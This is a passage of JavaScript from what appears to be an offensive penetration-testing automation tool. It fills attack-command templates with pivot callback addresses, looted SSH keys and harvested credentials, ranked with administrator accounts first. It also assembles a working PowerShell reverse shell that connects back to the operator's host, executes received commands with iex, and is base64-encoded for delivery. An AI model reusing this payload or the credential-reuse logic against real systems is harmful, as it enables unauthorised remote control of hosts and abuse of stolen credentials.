      if (!chosen) chosen = isWifiMouse ? (effLport === '80' ? '443' : '80') : (wantArsenal ? '80' : (effLport === '8000' ? '8080' : '8000'));
    }
    var dualPortKey = chosen || activePort;
    var stResult = {
      port: chosen,
      activePort: activePort,
      activeDir: activeDir,
      servesTools: activeServesTools,
      activeIsDualReceiver: Boolean(dualPortKey && portOwners[dualPortKey] && portOwners[dualPortKey].dualReceiver),
      busyPorts: busyPorts,
      portOwners: portOwners,
      explicit: false
    };
    if (stCacheKey && stFrame) {
      if (!stFrame._stagingHttpCache) stFrame._stagingHttpCache = Object.create(null);
      stFrame._stagingHttpCache[stCacheKey] = stResult;
    }
    return stResult;
  }

  function _resolvePivotCallbackIp(facts, eng, tgt, frameOpt) {
    var tgtStr = String(tgt || '').trim();
    if (!/^(?:\d{1,3}\.){3}\d{1,3}$/.test(tgtStr)) return '';
    var pivCache = frameOpt && (frameOpt._pivCbByTgt || (frameOpt._pivCbByTgt = Object.create(null)));
    if (pivCache && Object.prototype.hasOwnProperty.call(pivCache, tgtStr)) {
      return pivCache[tgtStr];
    }
    var storePiv = (root.OBOL && root.OBOL.store && typeof root.OBOL.store.pivotRouteForTarget === 'function')
      ? root.OBOL.store.pivotRouteForTarget(tgtStr)
      : null;
    var allFacts = [];
    if (eng && Array.isArray(eng.facts)) allFacts = eng.facts;
    else if (facts && Array.isArray(facts.facts)) allFacts = facts.facts;
    else if (Array.isArray(facts)) allFacts = facts;
    var anyTunnelFact = !!storePiv;
    if (!anyTunnelFact) {
      for (var tfi = 0; tfi < allFacts.length; tfi++) {
        var tf = allFacts[tfi];
        if (tf && tf.state !== 'refuted' && (tf.kind === 'tunnel.route' || tf.kind === 'tunnel.socks' || tf.kind === 'pivot.tunnel.active' || tf.kind === 'tunnel.reachable_via_pivot')) {
          anyTunnelFact = true;
          break;
        }
      }
    }
    if (!anyTunnelFact) {
      if (pivCache) pivCache[tgtStr] = '';
      return '';
    }
    var packRouted = !!(root.OBOL && root.OBOL.pack && typeof root.OBOL.pack.isPivotRoutedTarget === 'function'
      && root.OBOL.pack.isPivotRoutedTarget(facts, eng, tgtStr));
    function ipMatchesSub(ip, sub) {
      if (!ip || !sub) return false;
      if (root.OBOL && root.OBOL.pack && typeof root.OBOL.pack.ipInCidrPrefix === 'function') {
        if (root.OBOL.pack.ipInCidrPrefix(ip, sub)) return true;
      }
      var ipM = /^(\d{1,3}\.\d{1,3}\.\d{1,3})\./.exec(String(ip).trim());
      var subM = /^(\d{1,3}\.\d{1,3}\.\d{1,3})\./.exec(String(sub).trim());
      return !!(ipM && subM && ipM[1] === subM[1]);
    }
    var pivHost = '', pivSub = '';
    if (storePiv) {
      if (storePiv.active === false || storePiv.tunnelKind === 'socks' || /\b(?:chisel|socks|ssh-dynamic)\b/i.test(String(storePiv.via || ''))) {
        return '';
      }
      if (storePiv.via === 'ligolo' && storePiv.pivotHost && root.OBOL && root.OBOL.pack && root.OBOL.pack.ligoloAwaitingKernelRoute && root.OBOL.pack.ligoloAwaitingKernelRoute(facts, eng, storePiv.pivotHost)) {
        return '';
      }
      pivHost = String(storePiv.pivotHost || '').trim();
      pivSub = String(storePiv.subnet || '').trim();
    }
    if (!pivHost || !pivSub) {
      for (var fi = 0; fi < allFacts.length; fi++) {
        var f = allFacts[fi];
        if (!f || f.state === 'refuted' || !f.value) continue;
        if (f.kind === 'tunnel.socks' || (f.kind === 'tunnel.reachable_via_pivot' && (f.value.tunnelKind === 'socks' || /\b(?:chisel|socks|ssh-dynamic)\b/i.test(String(f.value.via || ''))))) {
          if (f.value.subnet && ipMatchesSub(tgtStr, f.value.subnet)) return '';
        }
        if ((f.kind === 'tunnel.route' || f.kind === 'pivot.tunnel.active') && f.value.active !== false) {
          var sub = String(f.value.subnet || '').trim();
          var via = String(f.value.via || f.value.type || '').trim();
          if (f.value.tunnelKind === 'socks' || /\b(?:chisel|socks|ssh-dynamic)\b/i.test(via)) continue;
          if (sub && ipMatchesSub(tgtStr, sub)) {
            pivSub = pivSub || sub;
            pivHost = pivHost || String(f.value.pivot || f.value.pivotHost || (/^host:/.test(f.scope || '') ? f.scope.slice(5) : '')).trim();
          }
        }
      }
    }
    if (!pivHost && !packRouted) {
      if (pivCache) pivCache[tgtStr] = '';
      return '';
    }
    if (!pivSub) pivSub = tgtStr.replace(/\.\d+$/, '.0/24');
    var candHosts = [];
    for (var hi = 0; hi < allFacts.length; hi++) {
      var hf = allFacts[hi];
      if (!hf || hf.state === 'refuted' || !hf.value) continue;
      if (hf.kind !== 'scan.local.interfaces' && hf.kind !== 'pivot.candidate') continue;
      var hScope = /^host:/.test(hf.scope || '') ? hf.scope.slice(5).trim() : '';
      if (pivHost && hScope && hScope !== pivHost) continue;
      var ifList = Array.isArray(hf.value.interfaces) ? hf.value.interfaces : [];
      for (var ii = 0; ii < ifList.length; ii++) {
        var ifaceIp = String((ifList[ii] && ifList[ii].ip) || ifList[ii] || '').trim();
        if (!/^(?:\d{1,3}\.){3}\d{1,3}$/.test(ifaceIp)) continue;
        if (ifaceIp === tgtStr || ifaceIp === pivHost || /^(?:127\.|169\.254\.)/.test(ifaceIp)) continue;
        if (ipMatchesSub(ifaceIp, pivSub) || ipMatchesSub(ifaceIp, tgtStr)) {
          candHosts.push(ifaceIp);
        }
      }
    }
    var cbOut = candHosts[0] || '';
    if (pivCache) pivCache[tgtStr] = cbOut;
    return cbOut;
  }

  function _cleanSshKeyToken(raw) {
    var s = String(raw || '').replace(/^[\s'"`\u2018\u2019\u201c\u201d]+|[\s'"`\u2018\u2019\u201c\u201d]+$/g, '').trim();
    s = s.replace(/\s+\.\.\.\s+done\.?\s*$/i, '').trim();
    if (!s || /(?:^|[\\/])\.listing$/i.test(s) || /\.pub(?:\s|$)/i.test(s)) return '';
    return s;
  }

  function _extractSshKeyFromCmdStr(cmdStr) {
    var m = /(?:^|[\s;|&])(?:ssh|scp|sftp)\b[^\r\n;|&]*?(?:^|\s)-i\s*(?:"([^"\r\n]+)"|'([^'\r\n]+)'|\u2018([^\u2019\r\n]+)\u2019|\u201c([^\u201d\r\n]+)\u201d|([^\s"'`\u2018\u2019\u201c\u201d;|&]+))/.exec(String(cmdStr || ''));
    return m ? _cleanSshKeyToken(m[1] || m[2] || m[3] || m[4] || m[5] || '') : '';
  }

  function _selectSshKeyContext(fvals, ctx, opts, tgt, cacheEng, isExplicitAnon) {
    var SYS_KEY_USER_RE = /^(?:root|admin|administrator|guest|nobody|www-data|daemon|bin|sys|sync|games|man|lp|mail|news|uucp|proxy|backup|list|irc|gnats|syslog|_apt|messagebus|sshd)$/i;
    var candList = [], byExact = Object.create(null), byBase = Object.create(null);
    function pushCandidate(skv, isReuse) {
      if (!skv || typeof skv !== 'object') skv = skv ? { path: String(skv) } : {};
      var rawKp = skv.ssh_key_path || skv.sshKeyPath || skv.keyPath || skv.key_path || skv.keyfile || skv.path || skv.file || '';
      var kp = _cleanSshKeyToken(rawKp);
      if (!kp) return;
      var base = kp.replace(/^.*[\\/]/, '');
      var uHint = String(skv.user || skv.username || skv.owner || '').trim();
      if (!uHint) {
        var pm = /(?:\/home\/|\/Users\/|\\Users\\)([A-Za-z0-9._-]+)(?:[\/\\]\.ssh\b|[\/\\])/i.exec(kp);
        if (pm && pm[1]) uHint = pm[1];
      }
      var kpLow = kp.toLowerCase(), baseLow = base.toLowerCase();
      var idx = byExact[kpLow];
      if (idx !== undefined) {
        if (uHint && !candList[idx].user) candList[idx].user = uHint;
        if (!isReuse && candList[idx].isReuse) candList[idx].isReuse = false;
        return;
      }
      var hasDir = /[\\/]/.test(kp);
      var bIdx = byBase[baseLow];
      if (bIdx !== undefined && bIdx >= 0 && /[\\/]/.test(candList[bIdx].path) !== hasDir) {
        if (hasDir) {
          delete byExact[candList[bIdx].pathLow];
          candList[bIdx].path = kp;
          candList[bIdx].pathLow = kpLow;
          byExact[kpLow] = bIdx;
        }
        if (uHint && !candList[bIdx].user) candList[bIdx].user = uHint;
        if (!isReuse && candList[bIdx].isReuse) candList[bIdx].isReuse = false;
        return;
      }
      var newIdx = candList.length;
      candList.push({ path: kp, base: base, pathLow: kpLow, baseLow: baseLow, user: uHint, isReuse: !!isReuse });
      byExact[kpLow] = newIdx;
      byBase[baseLow] = (byBase[baseLow] === undefined) ? newIdx : -1;
    }

    var nativeItems = fvals('loot.ssh_key').concat(fvals('credential.ssh_key')).concat(fvals('ssh.private_key'));
    nativeItems.forEach(function (kv) {
      if (kv && !kv.unvalidatedOnTarget && !kv.reuseHypothesis) pushCandidate(kv, false);
    });
    nativeItems.forEach(function (kv) {
      if (kv && (kv.unvalidatedOnTarget || kv.reuseHypothesis)) pushCandidate(kv, true);
    });
    fvals('credential.certificate').forEach(function (cv) {
      if (cv && (cv.kind === 'private_key' || cv.ssh_key_path || cv.sshKeyPath || cv.keyPath || cv.key_path || cv.keyfile)) pushCandidate(cv, false);
    });
    fvals('credential.reuse_candidate').forEach(function (rv) {
      if (rv && (rv.ssh_key_path || rv.sshKeyPath || rv.keyPath || rv.key_path || rv.keyfile)) pushCandidate(rv, true);
    });

    var bestKeyUser = '';
    for (var ci = 0; ci < candList.length && !bestKeyUser; ci++) {
      if (!candList[ci].isReuse && candList[ci].user) bestKeyUser = candList[ci].user;
    }
    if (!bestKeyUser && ctx.ssh_user) bestKeyUser = String(ctx.ssh_user).trim();
    var authFacts = fvals('ssh.authenticated');
    if (!bestKeyUser) {
      for (var aui = authFacts.length - 1; aui >= 0; aui--) {
        if (authFacts[aui] && authFacts[aui].user) { bestKeyUser = String(authFacts[aui].user).trim(); break; }
      }
    }
    for (var ci2 = 0; ci2 < candList.length && !bestKeyUser; ci2++) {
      if (candList[ci2].user) bestKeyUser = candList[ci2].user;
    }
    if (!bestKeyUser) {
      var pathHintFacts = fvals('loot.files').concat(fvals('snmp.info')).concat(fvals('config.review'));
      for (var pfi = 0; pfi < pathHintFacts.length && !bestKeyUser; pfi++) {
        var pfM = /(?:\/home\/|\/Users\/|\\Users\\)([A-Za-z0-9._-]+)(?:[\/\\]\.ssh\b|"|,|\\)/i.exec(JSON.stringify(pathHintFacts[pfi] || {}));
        if (pfM && pfM[1] && !SYS_KEY_USER_RE.test(pfM[1])) bestKeyUser = pfM[1];
      }
    }
    if (!bestKeyUser) {
      var huVals = fvals('host.users');
      for (var hui = huVals.length - 1; hui >= 0 && !bestKeyUser; hui--) {
        var hul = (huVals[hui] && Array.isArray(huVals[hui].users)) ? huVals[hui].users : [];
        for (var huj = 0; huj < hul.length; huj++) {
          var huc = String((hul[huj] && typeof hul[huj] === 'object') ? (hul[huj].user || hul[huj].username || hul[huj].name || '') : (hul[huj] || '')).trim();
          if (huc && !SYS_KEY_USER_RE.test(huc)) { bestKeyUser = huc; break; }
        }
      }
    }
    if (!bestKeyUser) {
      var candUserVals = fvals('credential.candidate');
      for (var cui = 0; cui < candUserVals.length && !bestKeyUser; cui++) {
        var cuc = String((candUserVals[cui] && (candUserVals[cui].user || candUserVals[cui].username)) || '').trim();
        if (cuc && !SYS_KEY_USER_RE.test(cuc)) bestKeyUser = cuc;
      }
    }
    var rejFacts = fvals('ssh.key_rejected');
    if (!bestKeyUser) {
      for (var rsj = rejFacts.length - 1; rsj >= 0; rsj--) {
        if (rejFacts[rsj] && rejFacts[rsj].user) { bestKeyUser = String(rejFacts[rsj].user).trim(); break; }
      }
    }

    var actsList = (opts && Array.isArray(opts.activities))
      ? opts.activities
      : ((cacheEng && Array.isArray(cacheEng.activities)) ? cacheEng.activities : []);

    var provenKey = '';
    var provenSources = authFacts.concat(fvals('foothold.linux'));
    for (var pi = provenSources.length - 1; pi >= 0; pi--) {
      var pv = provenSources[pi] || {};
      var pk = _cleanSshKeyToken(pv.keyfile || pv.ssh_key_path || pv.key_path || pv.keyPath || '');
      if (!pk) continue;
      var pUser = String(pv.user || pv.username || pv.identity || '').trim();
      if (pUser && bestKeyUser && pUser.toLowerCase() !== bestKeyUser.toLowerCase()) continue;
      provenKey = pk;
      break;
    }
    if (!provenKey && actsList.length) {
      var bestProvenAt = -1;
      for (var ai = 0; ai < actsList.length; ai++) {
        var act = actsList[ai] || {};
        if (tgt && !_actMatchesTarget(act, tgt)) continue;
        if (_isFailedStepperActivity(act)) continue;
        var aCmd = String(act.command || act.dispatch || '');
        var aOut = String(act.output || act.stdout || '');
        if (!/\b(?:ssh|scp|sftp)\b/i.test(aCmd)) continue;
        if (/Permission denied\s*\(publickey|no mutual signature|invalid format|Enter passphrase|key_load_private/i.test(aOut)) continue;
        var aOk = (act.outcome && act.outcome.kind === 'success')
          || (Array.isArray(act.produced) && (act.produced.indexOf('ssh.authenticated') >= 0 || act.produced.indexOf('foothold.linux') >= 0));
        if (!aOk) continue;
        var ak = _extractSshKeyFromCmdStr(aCmd);
        if (!ak) continue;
        var aAt = Number(act.at || act.created_at || 0) || 0;
        if (!provenKey || (aAt > bestProvenAt)) {
          provenKey = ak;
          bestProvenAt = aAt;
        }
      }
    }
    if (provenKey) {
      return { keyPath: provenKey, user: bestKeyUser, isProven: true, hasKeys: candList.length > 0 };
    }

    var stateByIdx = candList.map(function () { return { triedStd: false, triedLegacy: false, hardBad: false, unprotected: false }; });
    function markKeyFailure(rawKey, cause, isLegacyFlag) {
      if (!candList.length) return;
      var kClean = _cleanSshKeyToken(rawKey);
      var matched = [];
      if (kClean) {
        var kl = kClean.toLowerCase();
        var kb = kClean.replace(/^.*[\\/]/, '').toLowerCase();
        if (byExact[kl] !== undefined) matched.push(byExact[kl]);
        else {
          for (var mi = 0; mi < candList.length; mi++) {
            if (candList[mi].baseLow === kb) matched.push(mi);
          }
        }
      } else {
        matched.push(0);
      }
      matched.forEach(function (idx) {
        var st = stateByIdx[idx];
        if (!st) return;
        if (cause === 'unprotected') { st.unprotected = true; return; }
        if (cause === 'bad_format' || cause === 'passphrase') { st.hardBad = true; return; }
        if (isLegacyFlag) st.triedLegacy = true;
        else st.triedStd = true;
      });
    }

    rejFacts.forEach(function (rv) {
      if (!rv) return;
      if (rv.user && bestKeyUser && String(rv.user).trim().toLowerCase() !== bestKeyUser.toLowerCase()) return;
      markKeyFailure(rv.keyfile || rv.key || rv.path || rv.file || '', rv.cause || 'publickey_denied', !!rv.legacyTried);
    });

    for (var fai = 0; fai < actsList.length; fai++) {
      var fAct = actsList[fai] || {};
      if (tgt && !_actMatchesTarget(fAct, tgt)) continue;
      var fCmd = String(fAct.command || fAct.dispatch || '');
      var fOut = String(fAct.output || fAct.stdout || '');
      if (!/\bssh\b/i.test(fCmd)) continue;
      if (/\buid=\d+\(|Last login:|Welcome to\b/i.test(fOut)) continue;
      if (/UNPROTECTED PRIVATE KEY|permissions\s+0?\d{3,4}\s+for\b.*\bare too open/i.test(fOut)) continue;
      var isRejAct = (fAct.outcome && (fAct.outcome.kind === 'rejected' || fAct.outcome.kind === 'authorization-denied'))
        || /Permission denied\s*\(publickey|no mutual signature|invalid format|Enter passphrase|key_load_private/i.test(fOut);
      if (!isRejAct) continue;
      var fKey = _extractSshKeyFromCmdStr(fCmd);
      if (!fKey) continue;
      var fUserM = /\s([A-Za-z0-9_.-]+)@[0-9A-Za-z._-]+/.exec(fCmd);
      if (fUserM && bestKeyUser && fUserM[1].toLowerCase() !== bestKeyUser.toLowerCase()) continue;
      var fLegacy = /(?:PubkeyAcceptedAlgorithms|PubkeyAcceptedKeyTypes|HostKeyAlgorithms)\s*=\s*\+?ssh-rsa\b/i.test(fCmd);
      var fCause = /invalid format|key_load_private/i.test(fOut) ? 'bad_format'
        : (/Enter passphrase|incorrect passphrase|bad passphrase/i.test(fOut) ? 'passphrase' : 'publickey_denied');
      markKeyFailure(fKey, fCause, fLegacy);
    }

    var pickedIdx = -1;
    for (var si = 0; si < candList.length; si++) {
      if (!stateByIdx[si].hardBad && !stateByIdx[si].triedLegacy) {
        pickedIdx = si;
        break;
      }
    }
    if (pickedIdx < 0 && candList.length) {
      for (var si2 = 0; si2 < candList.length; si2++) {
        if (!stateByIdx[si2].hardBad) { pickedIdx = si2; break; }
      }
    }
    if (pickedIdx < 0 && candList.length) pickedIdx = 0;
    var pickedPath = pickedIdx >= 0 ? candList[pickedIdx].path : '';
    var pickedNeedsLegacy = !!(pickedIdx >= 0 && stateByIdx[pickedIdx] && stateByIdx[pickedIdx].triedStd && !stateByIdx[pickedIdx].triedLegacy);
    return { keyPath: pickedPath, user: bestKeyUser, isProven: false, hasKeys: candList.length > 0, needsLegacy: pickedNeedsLegacy };
  }

  var _baseCtxCache = typeof WeakMap !== 'undefined' ? new WeakMap() : null;
  var _arsenalKeyCache = typeof WeakMap !== 'undefined' ? new WeakMap() : null;

  // Build the {{token}} context from facts + params (+ extra which wins).
  function buildContext(facts, opts) {
    opts = opts || {};
    var resolved = opts.context && opts.context.params ? opts.context : null;
    if (!resolved && facts && typeof facts.forAction === 'function' && opts.action && !opts.service && !opts.locus
        && (!opts.target || (facts._resolvedContext && opts.target === facts._resolvedContext.target))) {
      var af = facts.forAction(opts.action, { run: opts.command || '' });
      if (af && af._resolvedContext) resolved = af._resolvedContext;
    }
    if (!resolved && OBOL.context) {
      var activeEng = opts.engagement || (OBOL.store && OBOL.store.active && OBOL.store.active()) || null;
      resolved = OBOL.context.resolve({ engagement: activeEng, facts: facts, params: opts.params || (activeEng && activeEng.params) || {},
        target: opts.target, command: opts.command || '', service: opts.service, locus: opts.locus, actionId: opts.action && opts.action.id });
    }
    if (resolved) { facts = resolved.facts; opts = Object.assign({}, opts, { params: resolved.params, target: resolved.target }); }
    if (Array.isArray(facts) && OBOL.facts && OBOL.facts.FactSet) {
      facts = new OBOL.facts.FactSet(facts.map(function (x) {
        return (OBOL.facts && OBOL.facts.factFromJson) ? OBOL.facts.factFromJson(x) : x;
      }));
    }
    function fvals(kind) {
      if (!facts) return [];
      if (typeof facts.values === 'function') return facts.values(kind);
      return scopedValues(facts, kind, '');
    }
    var params = opts.params || {};
    var extra = opts.extra || {};
    var tgt = opts.target || params.target || params.rhost || '';
    var wsd = opts.workspace || { root: '.', scandir: 'scans', lootdir: 'loot', exploitdir: 'exploit', wwwdir: 'www', proofdir: 'proof' };
    var arProf = _arsenalProfile();

    var projObj = (_baseCtxCache && resolved && facts && !(opts.action && (opts.action.id === 'asrep-roast' || opts.action.id === 'kerberoast' || opts.action.id === 'ssh-key-login' || opts.action.id === 'ssh-key-troubleshoot')))
      ? Object.getPrototypeOf(facts) : null;
    if (projObj === Object.prototype) projObj = null;
    var projMap = projObj ? _baseCtxCache.get(projObj) : null;
    var cacheEng = (resolved && resolved.engagement) || opts.engagement || (root.OBOL && root.OBOL.store && typeof root.OBOL.store.active === 'function' ? root.OBOL.store.active() : null);
    var actLen = Array.isArray(opts.activities) ? opts.activities.length : ((cacheEng && Array.isArray(cacheEng.activities)) ? cacheEng.activities.length : 0);
    var portsKey = (OBOL.ports && cacheEng) ? OBOL.ports.cacheKey(cacheEng, tgt) : '';
    var stagingServesArsenal = _stagingCommandServesArsenal(opts);
    var selWebOrigKey = (cacheEng && cacheEng.ui && cacheEng.ui.selectedWebOriginByTarget && tgt) ? String(cacheEng.ui.selectedWebOriginByTarget[tgt] || '') : '';
    var isPivotSetupAct = !!(opts.action && /^pivot-/i.test(opts.action.id || ''));
    var frameObjCtx = resolved && resolved._frame;
    var pivCbIp = (!extra.lhost && !params._explicitLhost && !isPivotSetupAct) ? _resolvePivotCallbackIp(facts, cacheEng, tgt, frameObjCtx) : '';
    var baseKey = projObj
      ? [tgt, resolved.credentialId || '', resolved.selectionSource || '', (facts.facts && facts.facts.length) || 0, actLen, JSON.stringify(params), JSON.stringify(opts.profile || null), JSON.stringify(wsd), _arsenalRaw || '', portsKey, stagingServesArsenal ? '1' : '0', selWebOrigKey, pivCbIp, isPivotSetupAct ? '1' : '0'].join('\x01')
      : '';
    var ctx;
    if (projMap && projMap[baseKey]) {
      ctx = Object.assign({}, projMap[baseKey]);
    } else {
    ctx = Object.assign({ target: tgt || '<target>' }, paramsToInputs(params));
    if (tgt) ctx.target = tgt;

    var ports = openPorts(facts, tgt);
    if (ports.length) {
      var lowPorts = ports.filter(function (p) { return p < 49152; });
      var highEphemeralCount = ports.length - lowPorts.length;
      ctx.nmap_ports = (lowPorts.length > 0 && highEphemeralCount >= 3 ? lowPorts : ports).join(',');
    }

    var dom = firstVal(facts, 'ad.domain_known');
    var domStr = dom && String(dom.name || dom.domain || '').trim();
    if (!ctx.domain && domStr) {
      ctx.domain = domStr;
      ctx.basedn = domStr.split('.').map(function (p) { return 'DC=' + p; }).join(',');
      ctx.dc = domStr;
    }
    if (!ctx.domain) {
      var hdoms = fvals('host.domain').concat(fvals('dns.zone'));
      for (var hd = 0; hd < hdoms.length; hd++) {
        var dname = String((hdoms[hd] && (hdoms[hd].domain || hdoms[hd].name || hdoms[hd].zone)) || '').trim().replace(/\.+$/, '');
        if (dname) { ctx.domain = dname; break; }
      }
    }
    if (!ctx.domain) {
      var fqdns = fvals('host.fqdn');
      for (var fq = 0; fq < fqdns.length; fq++) {
        var fqStr = String(fqdns[fq].fqdn || fqdns[fq].name || '').trim().replace(/\.+$/, '');
        var fqParts = fqStr.split('.');
        if (fqParts.length >= 3) {
          ctx.domain = fqParts.slice(1).join('.');
          break;
        } else if (fqParts.length === 2 && !/^\d+$/.test(fqParts[0]) && /^[a-z]{2,}$/i.test(fqParts[1])) {
          ctx.domain = fqStr;
          break;
        }
      }
    }
    if (!ctx.domain) {
      var vhosts = fvals('web.vhost').concat(fvals('ssl.cert'));
      for (var vhi = 0; vhi < vhosts.length; vhi++) {
        var vhv = vhosts[vhi] || {};
        var rawVh = _extractCertCnHost(vhv.domain || vhv.vhost || vhv.host || vhv.cn || '');
        var vhStr = String(rawVh || '').trim().replace(/^\*\./, '').replace(/\.+$/, '');
        if (!vhStr || /^(?:\d{1,3}\.){3}\d{1,3}$/.test(vhStr) || vhStr.indexOf('.') < 0 || _isPoisonVhostOrCertHost(vhStr, true)) continue;
        var vhParts = vhStr.split('.');
        if (vhParts.length >= 3) { ctx.domain = vhParts.slice(1).join('.'); break; }
        if (vhParts.length === 2 && !/^\d+$/.test(vhParts[0]) && /^[a-z]{2,}$/i.test(vhParts[1])) { ctx.domain = vhStr; break; }
      }
    }
    if (!ctx.domain) {
      var woFallback = webOrigins(facts, { target: tgt, params: params, engagement: cacheEng, activities: opts.activities }).all || [];
      for (var woi = 0; woi < woFallback.length; woi++) {
        var woh = String((woFallback[woi] && woFallback[woi].host) || '').trim().replace(/\.+$/, '');
        if (!woh || /^(?:\d{1,3}\.){3}\d{1,3}$/.test(woh) || woh.indexOf(':') >= 0) continue;
        var woParts = woh.split('.');
        if (woParts.length >= 3) {
          ctx.domain = woParts.slice(1).join('.');
          break;
        } else if (woParts.length === 2 && !/^\d+$/.test(woParts[0]) && /^[a-z]{2,}$/i.test(woParts[1])) {
          ctx.domain = woh;
          break;
        }
      }
    }
    if (ctx.domain && !ctx.dc) ctx.dc = ctx.domain;
    if (!ctx.basedn) {
      var bases = fvals('ad.base_dn');
      for (var i = 0; i < bases.length; i++) {
        var bd = bases[i].base_dn || bases[i].basedn || '';
        if (bd) { ctx.basedn = bd; break; }
      }
    }
    // domain from params if facts didn't provide it, derive basedn
    if (!ctx.domain && params.domain && String(params.domain).trim() !== '.') ctx.domain = params.domain;
    if (ctx.domain && !ctx.basedn) {
      ctx.basedn = ctx.domain.split('.').map(function (p) { return 'DC=' + p; }).join(',');
    }
    if (!ctx.domain && params.authRealm && String(params.authRealm).trim() !== '.') ctx.domain = params.authRealm;

    // lhost: params-pinned, else a listener fact, else synced Loadout VPN IP, else leave for operator
    if (!ctx.lhost) {
      var lo = firstVal(facts, 'listener.open');
      if (lo && lo.lhost) ctx.lhost = lo.lhost;
      else if (arProf && arProf.lhost) ctx.lhost = arProf.lhost;
    }
    if (pivCbIp) {
      ctx._vpnLhost = ctx.lhost || '';
      ctx.lhost = pivCbIp;
      ctx.attacker_ip = pivCbIp;
      ctx._pivotCallbackIp = pivCbIp;
    }
    if (!extra.lport) {
      var lop = firstVal(facts, 'listener.open');
      if (OBOL.ports && OBOL.ports.resolveLport) {
        var lportRes = OBOL.ports.resolveLport(cacheEng, facts, {
          target: tgt,
          paramLport: params.lport || (lop && lop.lport) || ''
        });
        ctx.lport = (lportRes && lportRes.port) || (lop && lop.lport) || (params.lport && params.lport !== '4444' ? params.lport : '') || '443';
        ctx._lportMeta = lportRes;
      } else if (!ctx.lport || ctx.lport === '4444') {
        ctx.lport = (lop && lop.lport) || params.lport || '443';
      }
    }
    if (!ctx.iface) ctx.iface = params.lhost_iface || (arProf && arProf.lhost_iface) || 'tun0';
    if (!ctx.arsenal_www) ctx.arsenal_www = (arProf && arProf.wwwdir) || '/home/kali/.obol/arsenal/www';
    if (ctx.arsenal_www && ctx.arsenal_www.indexOf('~/') === 0) {
      ctx.arsenal_www = ((arProf && arProf.home) || '/home/kali') + ctx.arsenal_www.slice(1);
    }
    if (!ctx.tooldir) ctx.tooldir = params.toolsDir || (arProf && arProf.tooldir) || '~/tools';
    var stHttp = resolveStagingHttpState(cacheEng, facts, params, Object.assign({}, opts, { servesArsenal: stagingServesArsenal, lport: ctx.lport, _frame: frameObjCtx }));
    var defaultStageFallback = stagingServesArsenal ? '80' : '8000';
    if (!ctx.lhttp_port) ctx.lhttp_port = stHttp.port || defaultStageFallback;
    if (!ctx.stage_port) ctx.stage_port = stHttp.port || defaultStageFallback;
    if (!ctx.attacker_port) ctx.attacker_port = stHttp.port || defaultStageFallback;
    if (!ctx.ligolo_port) ctx.ligolo_port = OBOL.ports ? OBOL.ports.resolveTunnelPort(cacheEng, 'ligolo', facts, tgt) : '11601';
    if (!ctx.chisel_port) ctx.chisel_port = OBOL.ports ? OBOL.ports.resolveTunnelPort(cacheEng, 'chisel', facts, tgt) : '8080';
    if (ctx.chisel_port && String(ctx.chisel_port) === String(ctx.stage_port || stHttp.port || '')) {
      ctx.chisel_port = (String(ctx.chisel_port) === '8080') ? '9080' : '8080';
    }
    if (!ctx.socks_port) ctx.socks_port = OBOL.ports ? OBOL.ports.resolveTunnelPort(cacheEng, 'socks', facts, tgt) : '1080';
    ctx._stagingHttp = stHttp;
    if (!ctx.srvhost && ctx.lhost) ctx.srvhost = ctx.lhost;
    if (!ctx.srvport) {
      var usedSrvSet = {};
      if (ctx.lport) usedSrvSet[String(ctx.lport)] = true;
      var stSrvPort = stHttp && stHttp.port ? String(stHttp.port) : '';
      if (stSrvPort && !usedSrvSet[stSrvPort]) {
        ctx.srvport = stSrvPort;
      } else {
        var srvPool = ['8080', '8000', '8081', '8888', '9090', '8443'];
        for (var spi = 0; spi < srvPool.length; spi++) {
          if (!usedSrvSet[srvPool[spi]]) { ctx.srvport = srvPool[spi]; break; }
        }
        if (!ctx.srvport) ctx.srvport = (String(ctx.lport || '') === '8080') ? '8000' : '8080';
      }
    }
    if (!ctx.ps_revshell_b64 && ctx.lhost && ctx.lhost !== '{{lhost}}' && !/^</.test(String(ctx.lhost))) {
      var psCbPort = ctx.lport || '443';
      var psRevRaw = "$c=New-Object Net.Sockets.TCPClient('" + String(ctx.lhost) + "'," + String(psCbPort) + ");$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$sb=([text.encoding]::ASCII).GetBytes($r+'PS> ');$s.Write($sb,0,$sb.Length)}";
      ctx.ps_revshell_b64 = toBase64Utf16Le(psRevRaw);
    }

    // credentials: prefer credential.available then credential.plaintext. IDENTITY-COHERENT fill - never
    // pair one credential's username with another's secret. `-u svc-alfresco -H <administrator-hash>` just
    // fails auth; the user and the secret must come from the SAME credential. When params already pin a
    // user, fill that same user's secret; otherwise adopt the first credential wholesale.
    var isExplicitAnon = !(opts.action && opts.action.id === 'ssh-key-login') && !!(resolved && (
      (resolved.selectionSource === 'explicit' && !resolved.credentialId)
      || (resolved.engagement && resolved.engagement.context && resolved.engagement.context.anonymousByTarget && tgt && resolved.engagement.context.anonymousByTarget[tgt])
    ));
    if (!resolved || (!isExplicitAnon && !ctx.user && !ctx.password && !ctx.nthash && opts.action && opts.action.id === 'validate-credential')) {
    var creds = fvals('credential.available');
    if (!creds.length) creds = fvals('credential.plaintext');
    if (!creds.length && resolved && Array.isArray(resolved.allScopedFacts)) {
      creds = resolved.allScopedFacts.filter(function (sf) {
        return sf && sf.state === 'supported' && (sf.kind === 'credential.available' || sf.kind === 'credential.plaintext') && sf.value;
      }).map(function (sf) { return sf.value; });
    }
    if (!creds.length && resolved && resolved.engagement && Array.isArray(resolved.engagement.facts)) {
      creds = resolved.engagement.facts.filter(function (ef) {
        return ef && (!ef.state || ef.state === 'supported') && (ef.kind === 'credential.available' || ef.kind === 'credential.plaintext') && ef.value;
      }).map(function (ef) { return ef.value; });
    }
    function _lc(x) { return String(x == null ? '' : x).toLowerCase(); }
    function _credRank(c) {
      if (!c) return -1;
      var s = 0;
      if (c.admin) s += 4;
      if (/^administrator$/i.test(c.user || '')) s += 2;
      if (c.validated) s += 2;
      if (c.password || c.secret || c.nthash || c.hash) s += 1;
      return s;
    }
    var rankedCreds = creds.map(function (c, i) { return { c: c, i: i, r: _credRank(c) }; })
      .sort(function (a, b) { return (b.r - a.r) || (b.i - a.i); })
      .map(function (x) { return x.c; });
    if (ctx.user) {
      for (var c = 0; c < rankedCreds.length; c++) {
        if (_lc(rankedCreds[c].user) !== _lc(ctx.user)) continue;
        if (!ctx.password && !ctx.nthash) {
          if (rankedCreds[c].password || rankedCreds[c].secret) ctx.password = rankedCreds[c].password || rankedCreds[c].secret;
